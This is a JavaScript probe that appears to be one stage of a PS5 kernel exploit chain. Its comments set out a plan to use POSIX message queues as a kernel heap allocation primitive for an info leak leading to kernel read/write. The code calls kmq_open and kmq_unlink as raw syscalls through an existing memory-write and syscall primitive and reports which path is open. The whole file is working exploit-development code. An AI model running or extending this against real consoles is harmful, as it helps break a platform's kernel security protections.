// mqueue reachability — the verdict-flipping probe. Both census passes converged: the ONLY
// generic construct that would be a persistent, readable, attacker-sized 4096-keg getter is
// POSIX mqueue (kmq_timedsend malloc(hdr+msgsize) in the general keg, held until mq_receive,
// copied back out with a ~0x20 header). Master says kmq_* are nosys, but neither census pass
// could confirm that statically (Sony sysent layout defeated pattern-scan). This settles it:
//   kmq_open(O_CREAT|O_RDWR) >= 0  -> mqueue REACHABLE: generic 4096-keg getter -> α-leak ->
//                                     linchpin -> R/W via F7's (console-confirmed) carrier
//   kmq_open == -1                 -> nosys/sandbox-blocked (errno would say which; -1 either way
//                                     under the cerror collapse). Generic surface then truly dead.
// kmq_open=457(0x1c9), kmq_unlink=462(0x1ce) — verified against 14.22 syscallnames.
// Non-destructive: creates one mq and unlinks it. Back up payload.js to a UNIQUE name first.

const SYS_GETPID = 0x14;
const SYS_KMQ_OPEN = 0x1c9;
const SYS_KMQ_UNLINK = 0x1ce;
// O_CREAT (0x200) and O_RDWR (2) are core.js globals — do not redeclare.

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let mq = null;

function poc_run() {
  const name = '/ps5mqprobe';
  const path = malloc(name.length + 1);
  for (let i = 0; i < name.length; i++) write8(path + i, name.charCodeAt(i));
  write8(path + name.length, 0);

  // kmq_open(path, O_CREAT|O_RDWR, 0666, attr=NULL) — NULL attr => kernel defaults
  const open = poc_syscall(SYS_KMQ_OPEN, [path, O_CREAT | O_RDWR, 0x1b6, 0]);
  const unlink = poc_syscall(SYS_KMQ_UNLINK, [path]);

  // slots: 0 getpid, 1 kmq_open, 2 kmq_unlink
  mq = { open: 1, unlink: 2 };
  return [open, unlink];
}

function poc_main() {
  if (!mq) { beacon('MQ', 'state missing'); flush_beacons(); return; }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const o = slot(mq.open);
  const u = slot(mq.unlink);

  beacon('MQ', `kmq_open=${o} kmq_unlink=${u}`);
  flush_beacons();

  let verdict;
  if (o >= 0) verdict = `mqueue REACHABLE (mqd=${o}) — generic 4096-keg getter available; next: size a message to 2048 via mq_attr and read back +0x20. This is the α-leak carrier.`;
  else verdict = 'kmq_open=-1 — mqueue nosys or sandbox-blocked; generic 4096-keg getter still absent (confirms both census passes). Leak must come from a device-ioctl getter or a <=2048 UAF victim.';
  beacon('MQ', `VERDICT ${verdict}`);
  flush_beacons();
}
